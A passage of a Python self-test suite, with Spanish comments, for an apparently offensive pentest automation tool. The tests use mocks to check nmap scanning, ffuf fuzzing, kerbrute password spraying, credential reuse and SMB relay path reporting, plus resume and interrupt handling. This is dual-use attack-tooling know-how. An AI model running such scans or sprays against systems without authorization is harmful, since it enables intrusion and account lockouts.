            globals()["run"], globals()["RESUME"] = _real_run_nm, False

        # udp_scan sin XML (timeout) deja constancia: no es «0 puertos UDP»
        _real_nr_u = _nmap_run
        globals()["_nmap_run"] = lambda cmd, timeout, outfile: None
        try:
            _TLS.nmap_problems = {}
            with _ctxn.redirect_stdout(_ion.StringIO()):
                assert udp_scan("1.2.3.4", Path(_td)) == [] and _TLS.nmap_problems.get("udp")
        finally:
            globals()["_nmap_run"] = _real_nr_u
            _TLS.nmap_problems = {}

    def _deep_cut(ip_, ports_, nmapdir, *a, **k):            # run() mató a nmap: XML a medias
        (nmapdir / "deep.xml").write_text("<nmaprun><host>")
        return None

    def _udp_cut(ip_, nmapdir, **k):
        _TLS.nmap_problems["udp"] = "nmap superó el timeout o no se pudo lanzar"
        return []
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"deep_scan": _deep_cut})
        assert any("Fase 2" in t and "INCOMPLETO" in t for t in _texts(_d)), _texts(_d)
        _r, _b, _d = _run_fake(_td, argv=["--resume"], over={"deep_scan": _deep_cut})
        assert any("Fase 2" in t and "INCOMPLETO" in t for t in _texts(_d)), "en --resume también"

    def _deep_timedout(ip_, ports_, nmapdir, *a, **k):       # XML válido, pero --host-timeout agotado
        (nmapdir / "deep.xml").write_text('<nmaprun><host timedout="true"/><runstats>'
                                          '<finished exit="success"/></runstats></nmaprun>')
        return {"ports": [dict(_SVC80)], "host": {}}
    with tempfile.TemporaryDirectory() as _td:
        for _argv_to in ([], ["--resume"]):
            _r, _b, _d = _run_fake(_td, argv=_argv_to, over={"deep_scan": _deep_timedout})
            assert any("--host-timeout" in t and "INCOMPLETO" in t for t in _texts(_d)), (_argv_to, _texts(_d))
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"udp_scan": _udp_cut, "is_root": lambda: True})
        assert any("barrido UDP FALLÓ" in t for t in _texts(_d)), _texts(_d)

    # E1: la cobertura sale de lo que de VERDAD corrió, no de los flags
    def _cov(data):
        return " | ".join(t for f in data["footprints"] if f["proto"] == "coverage" for _s, t in f["findings"])

    def _boom(*a, **k):
        raise RuntimeError("boom-de-prueba")
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--nikto", "--nuclei", "--top"])
        _c = _cov(_d)
        assert "Se pidió --nikto pero NO llegó" in _c and "Se pidió --nuclei" in _c and "--top" in _c, _c
        assert "No se hizo fuzzing" not in _c, _c
        assert [f["proto"] for f in _d["footprints"]].count("coverage") == 1
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"_sin_herramientas": ("ffuf",)})
        assert "ffuf no está instalado" in _cov(_d), _cov(_d)
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--no-footprint", "--no-searchsploit", "--no-creds", "--port", "80"])
        _c = _cov(_d)
        assert all(x in _c for x in ("footprint por protocolo", "conocidos con searchsploit", "por defecto",
                                      "--port (80)")), _c

    def _creds_fp(sev):
        def _f(*a, **k):
            return [{"proto": "smb", "title": "SMB (cred)", "ports": [445], "steps": [], "next": [],
                     "missing": [], "findings": [(sev, "SMB: resultado de la credencial aportada")]}]
        return _f
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["-u", "bob", "-p", "mala"], over={"provided_creds_check": _creds_fp("info")})
        assert "NINGUNA quedó confirmada" in _cov(_d), _cov(_d)
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["-u", "bob", "-p", "buena"], over={"provided_creds_check": _creds_fp("alta")})
        assert "AUTENTICADO" not in _cov(_d) and "NINGUNA" not in _cov(_d), _cov(_d)
        _r, _b, _d = _run_fake(_td, argv=["--resume"])          # sin -u: la cred confirmada se recarga
        assert "AUTENTICADO" not in _cov(_d), _cov(_d)

    # E2: una fase o un protocolo que revienta queda en el informe y --resume lo reintenta
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"vuln_search": _boom})
        assert "«searchsploit» FALLÓ" in _cov(_d) and "searchsploit" not in _d["phases_done"], _cov(_d)

    _real_fps = footprint_services

    def _two_svcs(*a, **k):
        return {"ports": [dict(_SVC80, port=21, name="ftp"), dict(_SVC80, port=22, name="ssh")], "host": {}}

    def _ok_fp(proto):
        def _f(ip_, ports_, *a, **k):
            fpr = _fp(proto, proto.upper(), [x["port"] for x in ports_])
            fpr["findings"].append(("info", f"{proto}: enumerado-bien"))
            return fpr
        return _f
    _real_ftp, _real_ssh = fp_ftp, fp_ssh
    _e2 = {"footprint_services": _real_fps, "deep_scan": _two_svcs, "fast_ports": lambda *a, **k: [21, 22]}
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over=dict(_e2, fp_ssh=_ok_fp("ssh"), fp_ftp=_boom))
        assert "footprint:parcial" in _d["phases_done"] and "footprint" not in _d["phases_done"], _d["phases_done"]
        assert any("el footprint FALLÓ" in t and "boom-de-prueba" in t for t in _texts(_d)), _texts(_d)
        assert "FTP — footprint FALLIDO: NO se comprobó" in _cov(_d), _cov(_d)
        assert "fase footprint ftp" in (_b / "error.log").read_text()
        # --resume --no-footprint no tira lo que sí se obtuvo, y sigue constando como parcial
        _r, _b, _d = _run_fake(_td, argv=["--resume", "--no-footprint"], over=_e2)
        assert "footprint:parcial" in _d["phases_done"] and any("ssh: enumerado-bien" in t for t in _texts(_d)), _d
        # --resume lo reintenta; lo que falla AHORA pero salió bien antes se conserva
        _r, _b, _d = _run_fake(_td, argv=["--resume"], over=dict(_e2, fp_ssh=_boom, fp_ftp=_ok_fp("ftp")))
        assert "footprint" in _d["phases_done"] and "footprint:parcial" not in _d["phases_done"], _d["phases_done"]
        assert {t for t in _texts(_d) if "enumerado-bien" in t} == {"ssh: enumerado-bien", "ftp: enumerado-bien"}
    assert fp_ftp is _real_ftp and fp_ssh is _real_ssh

    # E4/E5: ni un Ctrl-C ni un fallo de ffuf pueden leerse como «sin resultados»
    _web80 = {"port": 80, "tunnel": "", "name": "http"}
    _real_rf5, _real_vs5 = run_ffuf, _vhost_sig
    globals()["_vhost_sig"] = lambda *a, **k: (None, 0, "")   # sin red

    def _ffuf_rc(rc, stop=False):
        def _f(url, wl, outfile, scheme, extra, **kw):
            kw["info"].update(rc=rc, elapsed=1.0, maxtime=600)
            if stop:
                _FUZZ_STOP.set()
            return []
        return _f
    with tempfile.TemporaryDirectory() as _td:
        try:
            for _rc5, _needle in ((1, "código 1"), (None, "no se pudo lanzar"), (-9, "timeout o señal")):
                globals()["run_ffuf"] = _ffuf_rc(_rc5)
                _pl = []
                with _ctxn.redirect_stdout(_ion.StringIO()):
                    fuzz_dirs("10.0.0.1", _web80, ["/x/a.txt"], None, Path(_td), partial=_pl)
                assert len(_pl) == 1 and _needle in _pl[0], (_rc5, _pl)
                _vp = []
                with _ctxn.redirect_stdout(_ion.StringIO()):
                    assert fuzz_vhost("10.0.0.1", _web80, "x.htb", "/x/a.txt", Path(_td), problems=_vp) == []
                assert _vp and _needle in _vp[0], (_rc5, _vp)
                assert "--fuzz-budget" not in _ffuf_hit_findings(80, [], partial=_pl)[0][1]
            # Ctrl-C en la 1ª lista: esa queda interrumpida y las demás, no lanzadas
            globals()["run_ffuf"] = _ffuf_rc(0, stop=True)
            _pl = []
            fuzz_dirs("10.0.0.1", _web80, ["/x/a.txt", "/x/b.txt"], None, Path(_td), partial=_pl)
            assert _pl == ["a.txt (interrumpida con Ctrl-C)", "b.txt (no lanzada: Ctrl-C)"], _pl
        finally:
            globals()["run_ffuf"], globals()["_vhost_sig"] = _real_rf5, _real_vs5
            _FUZZ_STOP.clear()

    _real_fdirs = fuzz_dirs

    def _fd_partial(*a, **k):
        k["partial"].append("wl.txt (ffuf FALLÓ, código 1)")
        return []
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"fuzz_dirs": _fd_partial})
        assert any(t.startswith("ffuf 80: cobertura PARCIAL") for t in _texts(_d)), _texts(_d)
        assert "Fuzzing de :80 PARCIAL" in _cov(_d), _cov(_d)

    # vhost fuzzing fallido → hueco en la cobertura (no «sin vhosts»)
    def _vh_fail(*a, **k):
        k["problems"].append("ffuf FALLÓ, código 1")
        return []
    with tempfile.TemporaryDirectory() as _td:
        _wlv = Path(_td) / "subs.txt"
        _wlv.write_text("www\n")
        _r, _b, _d = _run_fake(_td, argv=["--vhost", "x.htb", "--vhost-wordlist", str(_wlv)],
                               over={"fuzz_vhost": _vh_fail,
                                     "footprint_services": lambda *a, **k: ([], {})})
        assert "Vhost fuzzing de :80" in _cov(_d) and "sin vhosts" in _cov(_d), _cov(_d)

    # Ctrl-C en el primer puerto: el segundo, que no llegó a empezar, queda anotado
    def _two_web(*a, **k):
        return {"ports": [dict(_SVC80), dict(_SVC80, port=8000)], "host": {}}

    def _web2(*a, **k):
        return [{"proto": "web", "title": "Web", "ports": [n], "steps": [], "findings": [], "next": [],
                 "missing": []} for n in (80, 8000)], {}

    def _ctrlc(*a, **k):
        raise KeyboardInterrupt
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--stealth"],
                               over={"deep_scan": _two_web, "footprint_services": _web2, "fuzz_dirs": _ctrlc})
        assert any("ffuf 80:" in t and "interrumpido" in t for t in _texts(_d)), _texts(_d)
        assert any("ffuf 8000:" in t and "NO se llegó a fuzzear" in t for t in _texts(_d)), _texts(_d)
        assert ":8000 NO se llegó a fuzzear" in _cov(_d), _cov(_d)
    assert fuzz_dirs is _real_fdirs

    # E6: «Reproducible con» refleja los puertos que se escanearon de verdad
    def _meta(data):
        return " ".join(t for f in data["footprints"] if f["proto"] == "scan" for _s, t in f["findings"])
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--top"])
        assert "--top-ports 1000 10.9.9.9" in _meta(_d) and "-p- " not in _meta(_d), _meta(_d)
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--port", "80"])
        assert "-p 80 10.9.9.9" in _meta(_d), _meta(_d)
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, over={"fast_ports": lambda *a, **k: [80] if k.get("tag") == "fast_web" else []})
        assert "-p 80,443,8080,8443 10.9.9.9" in _meta(_d), _meta(_d)
        assert "SOLO se miraron 80/443/8080/8443" in _cov(_d), _cov(_d)

    # E7 + L4: el camino «desde una credencial de dominio» exige un login confirmado, y el relay
    # reflexivo ya existe cuando el reasoner corre
    def _relay_fps(*a, **k):
        smb = dict(_fp("smb", "SMB", [445]), _signing_disabled=True)
        rpc = dict(_fp("msrpc", "MSRPC", [135]), _coerce=True, _coerce_via="MS-EFSRPC")
        return [smb, rpc], {}

    def _adpath(data):
        return " ".join(t for f in data["footprints"] if f["proto"] == "adpath" for _s, t in f["findings"])

    def _cred_on(proto, sev):
        def _f(*a, **k):
            fpr = _fp(proto, "cred", [445])
            fpr["findings"].append((sev, "resultado de la credencial aportada"))
            return [fpr]
        return _f
    _relay = {"footprint_services": _relay_fps}
    for _pc, _argv7, _want in ((_cred_on("reuse-smb", "info"), ["-u", "a", "-p", "b"], False),
                               (_cred_on("reuse-ssh", "alta"), ["-u", "a", "-p", "b"], False),
                               (_cred_on("reuse-smb", "alta"), ["-u", "a", "-p", "b", "--local-auth"], False),
                               (_cred_on("reuse-smb", "alta"), ["-u", "a", "-p", "b"], True)):
        with tempfile.TemporaryDirectory() as _td:
            _r, _b, _d = _run_fake(_td, argv=_argv7, over=dict(_relay, provided_creds_check=_pc))
            assert ("desde una credencial de dominio" in _adpath(_d)) is _want, (_argv7, _adpath(_d))
            assert not _want or "relay reflexivo" in _adpath(_d), _adpath(_d)

    # E10: findings.json se escribe atómicamente; uno corrupto se avisa (no en silencio)
    with tempfile.TemporaryDirectory() as _td:
        _fa = Path(_td) / "findings.json"
        _fa.write_text('{"viejo": 1}')
        os.chmod(_fa, 0o640)
        _real_replace = os.replace

        def _kill_midway(*a, **k):
            raise KeyboardInterrupt            # Ctrl-C justo antes de publicar el fichero nuevo
        os.replace = _kill_midway
        try:
            try:
                write_reports(Path(_td), "10.0.0.1", [], {}, [], [], [], {}, [], None, quiet=True)
            except KeyboardInterrupt:
                pass
        finally:
            os.replace = _real_replace
        assert _fa.read_text() == '{"viejo": 1}', _fa.read_text()[:80]
        assert not [x for x in Path(_td).iterdir() if x.name.endswith(".tmp")]
        _atomic_write_text(_fa, '{"nuevo": 2}')
        assert json.loads(_fa.read_text()) == {"nuevo": 2} and (_fa.stat().st_mode & 0o777) == 0o640
        for _bad in ('{"a": ', '[1, 2]'):
            _fa.write_text(_bad)
            _out10 = _ion.StringIO()
            with _ctxn.redirect_stdout(_out10), _ctxn.redirect_stderr(_out10):
                assert _load_prev_findings(Path(_td)) is None
            assert "corrupto" in _out10.getvalue(), _out10.getvalue()

    # E8 + N8: si no se escanea → False (rc 1) y el informe viejo queda marcado; error.log es del run actual
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td)
        assert _r is not False and "last_run_failed" not in _d
        (_b / "error.log").write_text("fallo de un run antiguo\n")
        for _fp8 in (lambda *a, **k: [], lambda *a, **k: None):
            _r, _b, _d = _run_fake(_td, argv=["--port", "81"], over={"fast_ports": _fp8})
            assert _r is False and _d["ports"] and _d["last_run_failed"]["reason"], (_r, _d.get("last_run_failed"))
            for _doc8 in ("report.html", "report.md"):
                _t8 = (_b / _doc8).read_text(encoding="utf-8")
                assert _t8.count(_STALE_MARK) == 2 and "NO completó el escaneo" in _t8, _doc8
        assert not (_b / "error.log").exists()
        assert "run antiguo" in (_b / "error.log.anterior").read_text()
        with _ctxn.redirect_stdout(_ion.StringIO()):
            write_index(_td)
        assert "NO completó" in (Path(_td) / "index.html").read_text(encoding="utf-8")
        _r, _b, _d = _run_fake(_td)          # un run completo lo reescribe entero, sin marca
        assert "last_run_failed" not in _d and _STALE_MARK not in (_b / "report.html").read_text(encoding="utf-8")

    with tempfile.TemporaryDirectory() as _td:     # sin informe previo: queda en error.log (y en el índice)
        _r, _b, _d = _run_fake(_td, over={"fast_ports": lambda *a, **k: []})
        assert _r is False and _d is None and "NO escaneado" in (_b / "error.log").read_text()

    # _run_one_guarded: False si run_one dice que no escaneó o si peta (y entonces marca lo viejo)
    _real_r1 = run_one
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td)
        _a8 = _build_argparser().parse_args(["10.9.9.9", "-o", _td])

        def _crash8(*a, **k):
            raise RuntimeError("peta")
        try:
            globals()["run_one"] = lambda *a, **k: False
            assert _run_one_guarded("10.9.9.9", "", _a8) is False
            globals()["run_one"] = lambda *a, **k: None
            assert _run_one_guarded("10.9.9.9", "", _a8) is True
            (_b / "error.log").write_text("fase footprint smb\n")
            globals()["run_one"] = _crash8
            with _ctxn.redirect_stdout(_ion.StringIO()), _ctxn.redirect_stderr(_ion.StringIO()):
                assert _run_one_guarded("10.9.9.9", "", _a8) is False
        finally:
            globals()["run_one"] = _real_r1
        _el = (_b / "error.log").read_text()
        assert "fase footprint smb" in _el and "RuntimeError: peta" in _el, _el
        assert "RuntimeError" in json.loads((_b / "findings.json").read_text())["last_run_failed"]["reason"]

    # L12: --resume tras --no-banner SÍ recoge banners; si ya se recogieron, no re-sondea
    _calls12 = []
    _grab = {"grab_all_banners": lambda svcs, **k: _calls12.append(1)}
    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td, argv=["--no-banner"], over=_grab)
        assert not _calls12 and "banner" not in _d["phases_done"]
        _r, _b, _d = _run_fake(_td, argv=["--resume"], over=_grab)
        assert len(_calls12) == 1 and "banner" in _d["phases_done"], (_calls12, _d["phases_done"])
        _r, _b, _d = _run_fake(_td, argv=["--resume", "--no-banner"], over=_grab)
        assert len(_calls12) == 1 and "banner" in _d["phases_done"], (_calls12, _d["phases_done"])

    # L13: con el footprint reutilizado, ffuf sigue deduciendo extensiones con el whatweb
    def _web_ww(*a, **k):
        fpr = _fp("web", "Web", [80])
        _step(fpr, "whatweb -a 3 http://10.9.9.9:80/", True, "200 OK X-Powered-By[PHP/7.4]")
        return [fpr], {80: "200 OK X-Powered-By[PHP/7.4]"}
    _exts13 = []
    _ov13 = {"footprint_services": _web_ww,
             "fuzz_dirs": lambda ip_, p_, wls, e, *a, **k: _exts13.append(e) or []}
    with tempfile.TemporaryDirectory() as _td:
        _run_fake(_td, over=_ov13)
        _run_fake(_td, argv=["--resume"], over=_ov13)
        assert len(_exts13) == 2 and _exts13[0] == _exts13[1] and ".php" in _exts13[1], _exts13

    # L14: --no-udp manda también con --default-creds siendo root
    _calls14 = []
    with tempfile.TemporaryDirectory() as _td:
        _run_fake(_td, argv=["--default-creds", "--no-udp"],
                  over={"udp_scan": lambda *a, **k: _calls14.append(1) or [], "is_root": lambda: True})
        assert not _calls14, "UDP lanzado pese a --no-udp"

    # --resume --port 80 tras un -p-: se reutiliza lo amplio y los metadatos no dicen «solo el 80»
    with tempfile.TemporaryDirectory() as _td:
        def _fast_full(ip_, nmapdir, *a, **k):
            (nmapdir / "fast.xml").write_text('<nmaprun args="nmap -sS -p- 10.9.9.9"></nmaprun>')
            return [80]
        _run_fake(_td, over={"fast_ports": _fast_full})
        _r, _b, _d = _run_fake(_td, argv=["--resume", "--port", "80"])
        assert "-p- 10.9.9.9" in _meta(_d) and "--port" not in _cov(_d), (_meta(_d), _cov(_d))

    # L15 + L3: --resume --spray no vuelve a rociar lo ya rociado (riesgo de bloqueo) ni pierde el hallazgo
    _sprays, _spray_out = [], ["[+] VALID LOGIN:\t jon@corp.local:Welcome1\n"]

    def _kb_run(cmd, timeout=None, **kw):
        if "passwordspray" in cmd:
            _sprays.append(Path(cmd[-3]).read_text().split())
            return 0, _spray_out[0]
        return 0, ""

    def _dc_scan(*a, **k):
        return {"ports": [dict(_SVC80, port=n, name=nm) for n, nm in
                          ((88, "kerberos-sec"), (389, "ldap"), (445, "microsoft-ds"))], "host": {}}
    _sov = {"deep_scan": _dc_scan, "fast_ports": lambda *a, **k: [88, 389, 445], "run_capture": _kb_run,
            "_kerbrute_bin": lambda: "kb", "footprint_services": lambda *a, **k: ([], {})}
    _sargs = ["--spray", "Welcome1", "-D", "corp.local"]

    def _valid(data):
        return [t for t in _texts(data) if "VÁLIDA" in t]
    with tempfile.TemporaryDirectory() as _td:
        (Path(_td) / "10.9.9.9").mkdir()
        _uf = Path(_td) / "10.9.9.9" / "ad_users.txt"
        _uf.write_text("admin\njon\n")
        _r, _b, _d = _run_fake(_td, argv=_sargs, over=_sov)
        assert _sprays == [["admin", "jon"]] and len(_valid(_d)) == 1, (_sprays, _texts(_d))
        _sf = next(f for f in _d["footprints"] if f["proto"] == "spray")
        assert _sf["sprayed"] and "Welcome1" not in json.dumps(_sf["sprayed"]), _sf["sprayed"]
        _r, _b, _d = _run_fake(_td, argv=["--resume"] + _sargs, over=_sov)
        assert len(_sprays) == 1 and len(_valid(_d)) == 1, "repitió el spray o perdió el hallazgo"
        _r, _b, _d = _run_fake(_td, argv=["--resume"], over=_sov)
        assert len(_valid(_d)) == 1, "sin --spray se perdió el hallazgo"
        _uf.write_text("admin\njon\nnueva\n")
        _r, _b, _d = _run_fake(_td, argv=["--resume"] + _sargs, over=_sov)
        assert _sprays[-1] == ["nueva"], _sprays
        _r, _b, _d = _run_fake(_td, argv=["--resume", "--spray", "Otra", "-D", "corp.local"], over=_sov)
        assert _sprays[-1] == ["admin", "jon", "nueva"], _sprays
    for _out15, _again in (("USER LOCKED OUT and safe mode on! Aborting...\n", False),
                           ("NETWORK ERROR - Can't talk to KDC. Aborting...\n", True)):
        with tempfile.TemporaryDirectory() as _td:
            (Path(_td) / "10.9.9.9").mkdir()
            (Path(_td) / "10.9.9.9" / "ad_users.txt").write_text("admin\n")
            _sprays.clear()
            _spray_out[0] = _out15
            _r, _b, _d = _run_fake(_td, argv=_sargs, over=_sov)
            assert "Password Spraying (--spray): NO se comprobó" in _cov(_d), _cov(_d)
            _r, _b, _d = _run_fake(_td, argv=["--resume"] + _sargs, over=_sov)
            assert (len(_sprays) == 2) is _again, (_out15, len(_sprays))
    with tempfile.TemporaryDirectory() as _td:          # no es un DC: se dice, no silencio
        _r, _b, _d = _run_fake(_td, argv=["--spray", "x"])
        assert "NO lanzado: el objetivo no parece un controlador" in _cov(_d), _cov(_d)

    # L3 + N2: --resume --no-fuzz conserva tablas de fuzzing, vhosts y su fingerprint
    _vhw = []

    def _vh_fp(ip_, webs_, vhosts_):
        _vhw.append(1)
        fpr = _fp("vhost-web", "Fingerprint por vhost", [80])
        fpr["findings"].append(("info", "dev.x.htb (80): whatweb"))
        return fpr
    _vov = {"fuzz_vhost": lambda *a, **k: [{"host": "dev.x.htb", "status": 200, "length": 5}], "fp_vhost_web": _vh_fp}
    with tempfile.TemporaryDirectory() as _td:
        _wlv = Path(_td) / "subs.txt"
        _wlv.write_text("dev\n")
        _vargs = ["--vhost", "x.htb", "--vhost-wordlist", str(_wlv)]
        _r, _b, _d = _run_fake(_td, argv=_vargs, over=_vov)
        assert set(_d["web"]) == {"80", "dev.x.htb:80"} and _d["vhosts"] and len(_vhw) == 1, _d["web"]
        for _extra in (["--no-fuzz"], ["--no-fuzz", "--nikto"]):
            _r, _b, _d = _run_fake(_td, argv=["--resume"] + _vargs + _extra, over=_vov)
            assert set(_d["web"]) == {"80", "dev.x.htb:80"} and _d["vhosts"], (_extra, _d["web"], _d["vhosts"])
            assert sum(1 for t in _texts(_d) if t.startswith("ffuf 80: 1 ruta(s)/")) == 1, (_extra, _texts(_d))
            assert [f["proto"] for f in _d["footprints"]].count("vhost-web") == 1 and len(_vhw) == 1
        _r, _b, _d = _run_fake(_td, argv=["--resume"] + _vargs, over=_vov)     # re-fuzz: sin duplicar
        assert [len(h) for _dom, h in _d["vhosts"]] == [1], _d["vhosts"]

    # L11: un Ctrl-C (o un fallo) entre la Fase 5 y el fuzzing no pierde lo hecho ni deja «en curso»
    def _ctrl_c(*a, **k):
        raise KeyboardInterrupt

    def _fps_ok(*a, **k):
        fpr = _fp("ssh", "SSH", [22])
        fpr["findings"].append(("alta", "ssh: hallazgo-de-fase-5"))
        _fps_calls.append(1)
        return [fpr], {}
    _fps_calls = []

    def _partial_ok(data):
        assert data["preliminary"] is False and "footprint" in data["phases_done"], data["phases_done"]
        assert any("hallazgo-de-fase-5" in t for t in _texts(data)), _texts(data)
        assert "INTERRUMPIÓ" in _cov(data), _cov(data)
        assert "http-equiv" not in (_b / "report.html").read_text(encoding="utf-8")
    for _where in ({"creds_check": _ctrl_c}, {"provided_creds_check": _ctrl_c}, {"vuln_search": _ctrl_c},
                   {"fuzz_vhost": _ctrl_c}):
        with tempfile.TemporaryDirectory() as _td:
            _fps_calls.clear()
            _wlv = Path(_td) / "subs.txt"
            _wlv.write_text("dev\n")
            _a11 = ["-u", "a", "-p", "b", "--vhost", "x.htb", "--vhost-wordlist", str(_wlv)]
            _r, _b, _d = _run_fake(_td, argv=_a11, over=dict(_where, footprint_services=_fps_ok, _guarded=True))
            assert _r == "Ctrl-C", (_where, _r)
            _partial_ok(_d)
            _r, _b, _d = _run_fake(_td, argv=["--resume"] + _a11, over={"footprint_services": _fps_ok})
            assert len(_fps_calls) == 1, "repitió la Fase 5 que ya estaba hecha"

    with tempfile.TemporaryDirectory() as _td:          # Ctrl-C en la propia Fase 5 de un --resume
        _r, _b, _d = _run_fake(_td, over={"footprint_services": _fps_ok})
        _r, _b, _d = _run_fake(_td, argv=["--resume", "--nikto"],
                               over={"footprint_services": _ctrl_c, "_guarded": True})
        _partial_ok(_d)
    with tempfile.TemporaryDirectory() as _td:          # fallo interno fuera de las fases protegidas
        _r, _b, _d = _run_fake(_td, over={"footprint_services": _fps_ok, "_fill_netbios_placeholder": _boom,
                                          "discover_domains": lambda *a: ["x.htb"], "_guarded": True})
        assert _r is False
        _partial_ok(_d)
    with tempfile.TemporaryDirectory() as _td:          # kerbrute aún pendiente: el footprint no está completo
        _r, _b, _d = _run_fake(_td, over={"footprint_services": lambda *a, **k:
                                          ([dict(_fp("kerberos", "Kerberos", [88]), _pending_kerbrute=("x",))], {}),
                                          "creds_check": _ctrl_c, "_guarded": True})
        assert _d["phases_done"] and "footprint:parcial" in _d["phases_done"] and "footprint" not in _d["phases_done"]
    with tempfile.TemporaryDirectory() as _td:          # Ctrl-C durante nmap: el informe viejo se marca
        _run_fake(_td)
        _r, _b, _d = _run_fake(_td, over={"deep_scan": _ctrl_c, "_guarded": True})
        assert _r == "Ctrl-C" and "Ctrl-C" in _d["last_run_failed"]["reason"], _d.get("last_run_failed")

    # N4: el mismo hecho con otra severidad u otra credencial sale UNA vez, sin perder quién lo vio
    _n4 = _all_findings([], {}, [{"findings": [("info", "x"), ("media", "AD (cred alice): sin bloqueo")]},
                                 {"findings": [["alta", "x"], ["alta", "AD (cred bob): sin bloqueo"]]}], [])
    assert _n4 == [("alta", "x"), ("alta", "AD (cred alice, bob): sin bloqueo")], _n4
    assert _all_findings([], {}, [{"findings": _n4}, {"findings": [("alta", "AD (cred bob): sin bloqueo")]}], []) == _n4
    # N5: la metadata de Escaneo/Cobertura no cuenta como hallazgo; sus huecos (media) sí
    _n5 = _all_findings([], {}, [{"phase": "scanmeta", "findings": [("info", "meta")]},
                                 {"phase": "coverage", "findings": [("info", "a"), ("media", "hueco")]}], [])
    assert _n5 == [("media", "hueco")], _n5

    # N3: repetir --resume no acumula el mismo comando una y otra vez
    def _n3(out_, ok_, nxt):
        return {"proto": "reuse-smb", "title": "t", "ports": [445], "findings": [], "missing": [],
                "steps": [{"cmd": "nxc smb h", "ok": ok_, "output": out_, "note": ""}], "next": [nxt]}
    _m1 = _merge_creds_provided_footprint(_n3("10:00", True, "cmd -x   # uno"), _n3("10:05", True, "cmd -x   # dos"))
    assert [s["output"] for s in _m1["steps"]] == ["10:05"] and _m1["next"] == ["cmd -x   # dos"], _m1
    _m2 = _merge_creds_provided_footprint(_m1, _n3("caído", False, "cmd -x"))
    assert [s["output"] for s in _m2["steps"]] == ["caído", "10:05"], _m2["steps"]     # la que funcionó se queda
    _m3 = _merge_creds_provided_footprint(_m2, _n3("caído otra vez", False, "cmd -x"))
    assert [s["output"] for s in _m3["steps"]] == ["caído otra vez", "10:05"], _m3["steps"]

    # E12: solo la lista REAL cuenta como «ya conozco los usuarios», no un aviso que la menciona
    assert _AD_USERLIST_RE.match("AD (cred a): 5 usuarios del dominio (→ x): a, b")
    assert not _AD_USERLIST_RE.match("SMB (cred a): me salto --users/--rid-brute — la lista completa de usuarios "
                                     "del dominio ya se conoce")
    for _txt12, _want in (("AD (cred a): 5 usuarios del dominio: a", True),
                          ("LDAP (cred a): me salto --users — la lista completa de usuarios del dominio ya…", False)):
        _seen12 = []

        def _pcc(*a, _seen=_seen12, _txt=_txt12, **k):
            _seen.append(k.get("known_ad_users"))
            fpr = _fp("reuse-smb", "Credenciales", [445])
            fpr["findings"].append(("info", _txt))
            return [fpr]
        with tempfile.TemporaryDirectory() as _td:
            _a12 = ["-u", "a", "-p", "b"]
            _run_fake(_td, argv=_a12, over={"provided_creds_check": _pcc})
            _run_fake(_td, argv=["--resume"] + _a12, over={"provided_creds_check": _pcc})
        assert _seen12 == [False, _want], (_txt12, _seen12)

    # ── Argumentos (A1–A11) ──
    def _run_main(argv, rc=(), live=None):
        seen, out = [], _ion.StringIO()

        def _guarded(tip, tname, args, folder=None):
            seen.append((tip, args))
            return True
        fakes = {"_load_rc_args": lambda *a: list(rc), "preflight": lambda *a, **k: True, "_run_one_guarded": _guarded,
                 "write_index": lambda *a: None, "host_discovery": lambda *a, **k: live, "is_root": lambda: True}
        saved = {n: globals()[n] for n in list(fakes) + [
            "RESUME", "SNMP_WORDLIST", "NIKTO", "CMS_SCAN", "CRAWL", "CONNECT", "NUCLEI", "SPIDER", "SPIDER_PATTERN",
            "TUNNEL", "USERENUM_WORDLIST", "NO_USERENUM", "SPRAY_PASSWORDS", "SHOW_SECRETS", "VERBOSE", "LOOT",
            "LOOT_MAX_MB", "FUZZ_BUDGET_S"]}
        secrets_before, real_argv, real_which = set(_INFLIGHT_SECRETS), sys.argv, shutil.which
        globals().update(fakes)
        sys.argv = ["palantir"] + list(argv)
        shutil.which = lambda *a, **k: "/bin/true"
        try:
            with _ctxn.redirect_stdout(out), _ctxn.redirect_stderr(out):
                try:
                    code = main()
                except SystemExit as e:
                    code = e.code
        finally:
            globals().update(saved)
            sys.argv, shutil.which = real_argv, real_which
            _INFLIGHT_SECRETS.intersection_update(secrets_before)
        return code, seen, out.getvalue()

    with tempfile.TemporaryDirectory() as _td:
        _o = ["-o", _td]
        # A1: -w / --loot ya no se tragan el objetivo (tampoco desde ~/.palantirrc)
        for _argv, _rc in ((["-w", "a.txt", "10.10.10.5"], ()), (["10.10.10.5"], ["-w", "a.txt"]),
                           (["--loot", "10.10.10.5"], ()), (["10.10.10.5"], ["--loot"])):
            _code, _seen, _txt = _run_main(_argv + _o if not _rc else _o + _argv, rc=_rc)
            assert _code == 0 and [t for t, _ in _seen] == ["10.10.10.5"], (_argv, _rc, _code, _txt[-300:])
        _code, _seen, _txt = _run_main(["10.10.10.5", "--loot", "10"] + _o)
        assert _code == 0 and _seen[0][1].loot == 10.0, _txt
        _code, _seen, _txt = _run_main(["10.10.10.5", "--loot", "mucho"] + _o)
        assert _code == 2 and "tamaño en MB" in _txt, (_code, _txt[-200:])
        _code, _seen, _txt = _run_main(["10.10.10.5", "-w", "a.txt", "b.txt"] + _o)
        assert _code == 0 and _seen[0][1].wordlist == ["a.txt", "b.txt"], _txt[-200:]
